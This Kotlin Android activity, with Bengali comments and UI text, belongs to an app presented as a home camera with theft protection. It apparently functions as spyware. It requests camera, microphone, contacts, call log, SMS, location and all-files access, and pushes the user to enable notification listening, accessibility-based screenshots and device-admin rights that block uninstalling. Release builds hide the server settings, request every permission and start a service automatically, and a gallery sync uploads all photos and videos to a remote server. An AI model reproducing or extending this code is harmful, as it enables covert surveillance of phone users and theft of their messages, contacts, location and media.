package com.gharcam.app

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.core.content.ContextCompat

class MainActivity : Activity() {

    private lateinit var prefs: Prefs
    private val handler = Handler(Looper.getMainLooper())

    private lateinit var inServer: EditText
    private lateinit var inToken: EditText
    private lateinit var inLabel: EditText
    private lateinit var chkAuto: CheckBox
    private lateinit var chkMotion: CheckBox
    private lateinit var inMotionFilter: EditText
    private lateinit var tvStatus: TextView
    private lateinit var tvLog: TextView

    private fun corePerms(): Array<String> {
        val list = mutableListOf(Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) list += Manifest.permission.POST_NOTIFICATIONS
        return list.toTypedArray()
    }

    /** কন্টাক্ট ও কল লগ পড়ার অনুমতি — প্যানেলে তালিকা দেখানোর জন্য। */
    private fun dataPerms(): Array<String> = arrayOf(
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
    )

    private fun galleryPerms(): Array<String> =
        if (Build.VERSION.SDK_INT >= 33) {
            arrayOf(Manifest.permission.READ_MEDIA_IMAGES, Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

    private fun hasPerms(list: Array<String>): Boolean =
        list.all { ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED }

    private val refresh = object : Runnable {
        override fun run() {
            render()
            handler.postDelayed(this, 1000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        prefs = Prefs(this)

        inServer = findViewById(R.id.in_server)
        inToken = findViewById(R.id.in_token)
        inLabel = findViewById(R.id.in_label)
        chkAuto = findViewById(R.id.chk_auto)
        tvStatus = findViewById(R.id.tv_status)
        tvLog = findViewById(R.id.tv_log)

        // রিলিজ APK-তে সার্ভার URL ও ডিভাইস টোকেন বেক করা থাকে — ব্যবহারকারীকে কিছু লিখতে হয় না।
        val baked = BuildConfig.API_URL.isNotBlank() && BuildConfig.API_TOKEN.isNotBlank()
        if (baked) {
            prefs.serverUrl = BuildConfig.API_URL
            prefs.deviceToken = BuildConfig.API_TOKEN
            listOf(R.id.lbl_server, R.id.in_server, R.id.lbl_token, R.id.in_token).forEach {
                findViewById<android.view.View>(it)?.visibility = android.view.View.GONE
            }
        }

        inServer.setText(prefs.serverUrl)
        inToken.setText(prefs.deviceToken)
        inLabel.setText(prefs.deviceLabel.ifBlank { prefs.deviceModel })
        chkAuto.isChecked = prefs.autoStart

        chkMotion = findViewById(R.id.chk_motion)
        inMotionFilter = findViewById(R.id.in_motion_filter)
        chkMotion.isChecked = prefs.motionCapture
        inMotionFilter.setText(prefs.motionFilter)
        chkMotion.setOnCheckedChangeListener { _, checked -> prefs.motionCapture = checked }

        findViewById<Button>(R.id.btn_start).setOnClickListener { startCamService() }
        findViewById<Button>(R.id.btn_stop).setOnClickListener {
            startCamService(CamService.intent(this, CamService.ACTION_STOP))
            toast("সার্ভিস বন্ধ হচ্ছে")
        }
        findViewById<Button>(R.id.btn_perms).setOnClickListener {
            requestPermissions(corePerms() + galleryPerms() + dataPerms(), 42)
        }

        val chkGallery = findViewById<CheckBox>(R.id.chk_gallery_auto)
        chkGallery.isChecked = prefs.galleryAutoSync
        chkGallery.setOnCheckedChangeListener { _, checked -> prefs.galleryAutoSync = checked }
        findViewById<Button>(R.id.btn_gallery_sync).setOnClickListener { syncGallery() }
        findViewById<Button>(R.id.btn_battery).setOnClickListener { askBatteryExemption() }
        findViewById<Button>(R.id.btn_notif).setOnClickListener { openNotificationAccess() }
        findViewById<Button>(R.id.btn_screen).setOnClickListener { openScreenAccess() }
        findViewById<Button>(R.id.btn_admin).setOnClickListener { askDeviceAdmin() }
        findViewById<Button>(R.id.btn_storage).setOnClickListener { askAllFiles() }
        findViewById<Button>(R.id.btn_clear_log).setOnClickListener {
            AppLog.clear()
            render()
        }

        // বেক করা সেটআপ থাকলে প্রথমবার নিজেই পারমিশন চায়, তারপর সার্ভিস চালু করে দেয়।
        if (baked) {
            if (!hasPerms(corePerms())) {
                requestPermissions(corePerms() + galleryPerms() + dataPerms(), 42)
            } else {
                handler.postDelayed({ if (!CamService.running) startCamService() }, 400)
            }
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray,
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 42 && hasPerms(corePerms()) && !CamService.running) {
            startCamService()
        }
    }

    override fun onResume() {
        super.onResume()
        handler.post(refresh)
    }

    override fun onPause() {
        handler.removeCallbacks(refresh)
        super.onPause()
    }

    /* ─────────────────────────────── actions ─────────────────────────────── */

    private fun startCamService(intent: Intent? = null) {
        val server = inServer.text.toString().trim().trimEnd('/')
        val token = inToken.text.toString().trim()

        if (!server.startsWith("https://")) {
            toast("সার্ভার URL https:// দিয়ে শুরু হতে হবে")
            return
        }
        if (token.length < 8) {
            toast("ডিভাইস টোকেন বসান (অ্যাডমিন প্যানেল থেকে কপি করুন)")
            return
        }
        if (!hasPerms(corePerms())) {
            requestPermissions(corePerms(), 42)
            toast("আগে ক্যামেরা ও মাইক পারমিশন দিন")
            return
        }

        prefs.serverUrl = server
        prefs.deviceToken = token
        prefs.deviceLabel = inLabel.text.toString().trim().ifBlank { prefs.deviceModel }
        prefs.autoStart = chkAuto.isChecked
        prefs.motionCapture = chkMotion.isChecked
        prefs.motionFilter = inMotionFilter.text.toString().trim()

        val runIntent = intent ?: CamService.intent(this, CamService.ACTION_START)
        ContextCompat.startForegroundService(this, runIntent)
        toast("চালু হচ্ছে…")
        render()
    }

    /** প্যানেল থেকে স্ক্রিনশট নেওয়ার জন্য একবার অ্যাক্সেসিবিলিটি চালু করতে হয়। */
    private fun openScreenAccess() {
        if (ScreenService.enabled) {
            toast("স্ক্রিনশট আগেই চালু আছে ✅")
            return
        }
        if (Build.VERSION.SDK_INT < 30) {
            toast("স্ক্রিনশটের জন্য Android 11 বা নতুন ভার্সন লাগবে")
            return
        }
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            toast("তালিকা থেকে \"ঘর ক্যামেরা\" চালু করুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** ডিভাইস অ্যাডমিন চালু আছে কি না — থাকলে অ্যাপ সহজে ডিলিট হয় না। */
    private fun adminActive(): Boolean {
        return try {
            getSystemService(android.app.admin.DevicePolicyManager::class.java)
                .isAdminActive(ComponentName(this, AdminReceiver::class.java))
        } catch (e: Exception) {
            false
        }
    }

    /** চুরি-সুরক্ষা: একবার চাপ দিলে সিস্টেমের অনুমতির পর্দা খোলে। */
    private fun askDeviceAdmin() {
        if (adminActive()) {
            toast("চুরি-সুরক্ষা আগেই চালু আছে 🔒")
            return
        }
        try {
            startActivity(
                Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(
                        android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                        ComponentName(this, AdminReceiver::class.java),
                    )
                    .putExtra(
                        android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                        "এই অনুমতি দিলে চোর এই অ্যাপটা সহজে ডিলিট করতে পারবে না।",
                    ),
            )
            toast("\"Activate\" চাপুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** Android 11+ এ ফোনের যেকোনো ফোল্ডার পড়তে "সব ফাইল অ্যাক্সেস" লাগে। */
    private fun allFilesOk(): Boolean =
        Build.VERSION.SDK_INT < 30 || android.os.Environment.isExternalStorageManager()

    private fun askAllFiles() {
        if (allFilesOk()) {
            toast("ফাইল অ্যাক্সেস আগেই আছে ✅")
            return
        }
        try {
            startActivity(
                Intent(
                    Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName"),
                ),
            )
            toast("সুইচটা চালু করুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** ফোনের নিজের গ্যালারির সব ছবি/ভিডিও সার্ভারে তোলে। */
    private fun syncGallery() {
        if (!hasPerms(corePerms())) {
            requestPermissions(corePerms() + galleryPerms(), 42)
            toast("আগে পারমিশন দিন")
            return
        }
        if (!hasPerms(galleryPerms())) {
            requestPermissions(galleryPerms(), 43)
            toast("গ্যালারি পড়ার অনুমতি দিন")
            return
        }

        val server = inServer.text.toString().trim().trimEnd('/')
        val token = inToken.text.toString().trim()
        if (!server.startsWith("https://") || token.length < 8) {
            toast("আগে সার্ভার URL ও টোকেন দিয়ে চালু করুন")
            return
        }
        prefs.serverUrl = server
        prefs.deviceToken = token

        ContextCompat.startForegroundService(this, CamService.intent(this, CamService.ACTION_SYNC_GALLERY))
        toast("গ্যালারি সিঙ্ক শুরু — লগে অগ্রগতি দেখুন")
    }

    private fun notificationAccessEnabled(): Boolean {
        val flat = Settings.Secure.getString(contentResolver, "enabled_notification_listeners") ?: return false
        return flat.split(':').any { entry ->
            try {
                ComponentName.unflattenFromString(entry)?.packageName == packageName
            } catch (e: Exception) {
                false
            }
        }
    }

    private fun openNotificationAccess() {
        try {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            toast("তালিকা থেকে \"ঘর ক্যামেরা\" চালু করুন")
        } catch (e: Exception) {
            toast("নোটিফিকেশন অ্যাক্সেস সেটিংস খোলা যায়নি")
        }
    }

    private fun askBatteryExemption() {
        try {
            val pm = getSystemService(PowerManager::class.java)
            if (pm.isIgnoringBatteryOptimizations(packageName)) {
                toast("ব্যাটারি অপটিমাইজেশন ইতিমধ্যে বন্ধ আছে ✅")
                return
            }
            startActivity(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName"),
                ),
            )
        } catch (e: Exception) {
            try {
                startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            } catch (_: Exception) {
                toast("সেটিংস খোলা যায়নি")
            }
        }
    }

    /* ──────────────────────────────── render ──────────────────────────────── */

    private fun render() {
        val running = CamService.running
        val permsOk = hasPerms(corePerms())
        tvStatus.text = buildString {
            append(if (running) "🟢 সার্ভিস চালু" else "🔴 সার্ভিস বন্ধ")
            append("   ·   ")
            append(if (permsOk) "পারমিশন ঠিক আছে" else "পারমিশন নেই")
            append("   ·   ")
            append(if (hasPerms(galleryPerms())) "গ্যালারি পড়া যাবে" else "গ্যালারি পারমিশন নেই")
            append("   ·   ")
            append(if (notificationAccessEnabled()) "নোটিফিকেশন অ্যাক্সেস আছে" else "নোটিফিকেশন অ্যাক্সেস নেই")
            append("\n")
            append(if (adminActive()) "🔒 চুরি-সুরক্ষা চালু (ডিলিট বন্ধ)" else "🔓 চুরি-সুরক্ষা বন্ধ — উপরের বাটনে চালু করুন")
            append("   ·   ")
            append(if (allFilesOk()) "সব ফাইল পড়া যাবে" else "সব ফাইল অ্যাক্সেস নেই")
            append("\n")
            append(ServiceState.status)
        }
        tvLog.text = AppLog.text().ifBlank { "এখনো কোনো লগ নেই।" }
    }

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()
}
